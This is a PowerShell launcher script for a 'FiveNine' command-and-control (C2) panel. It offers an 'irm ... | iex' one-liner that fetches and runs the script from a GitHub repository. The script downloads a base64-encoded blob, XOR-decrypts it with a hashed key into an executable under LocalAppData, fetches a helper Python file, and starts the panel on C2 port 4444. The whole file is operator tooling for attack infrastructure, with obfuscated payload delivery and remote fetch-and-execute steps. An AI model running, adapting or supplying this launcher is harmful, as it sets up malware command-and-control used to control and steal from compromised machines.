# FiveNine panel launcher (packed): unpacks to %LOCALAPPDATA%\FiveNine and starts it
# usage:  & .\p.ps1 [c2_port] [web_port]   or   irm https://raw.githubusercontent.com/ezzwtwink-lang/fivenine-panel/main/p.ps1 | iex
$b='https://github.com/ezzwtwink-lang/fivenine-panel/releases/latest/download'
$key='fn-panel-9c4e17b0d2a65f38'
$port = if ($args.Count -ge 1 -and $args[0]) { [string]$args[0] } elseif ($env:FIVENINE_PORT) { $env:FIVENINE_PORT } else { '4444' }
$web  = if ($args.Count -ge 2 -and $args[1]) { [string]$args[1] } elseif ($env:FIVENINE_WEB)  { $env:FIVENINE_WEB }  else { '8080' }
$d=Join-Path $env:LOCALAPPDATA 'FiveNine'; New-Item -ItemType Directory -Force $d | Out-Null
$p=Join-Path $d 'FiveNine.exe'
$x=Join-Path $env:TEMP ('fnp_' + [guid]::NewGuid().ToString('N') + '.b64')
curl.exe -fsSL ($b + '/FiveNine.exe.x') -o $x --max-time 300
if (-not (Test-Path $x) -or (Get-Item $x).Length -lt 1000) { Remove-Item $x -Force -ErrorAction SilentlyContinue; throw 'panel download failed' }
$raw=[Convert]::FromBase64String((Get-Content -Raw $x))
$hk=[Security.Cryptography.SHA256]::Create().ComputeHash([Text.Encoding]::UTF8.GetBytes($key))
for($i=0;$i -lt $raw.Length;$i++){ $raw[$i]=$raw[$i] -bxor $hk[$i%32] }
[IO.File]::WriteAllBytes($p,$raw)
Remove-Item $x -Force -ErrorAction SilentlyContinue
$br=Join-Path $d 'panel_browser.py'
if (-not (Test-Path $br)) { try { curl.exe -fsSL 'https://raw.githubusercontent.com/ezzwtwink-lang/fivenine-panel/main/panel_browser.py' -o $br --max-time 60 } catch {} }
Start-Process -FilePath $p -ArgumentList $port,$web -WorkingDirectory $d
Write-Host "[+] FiveNine panel started: c2=$port web=$web dir=$d"
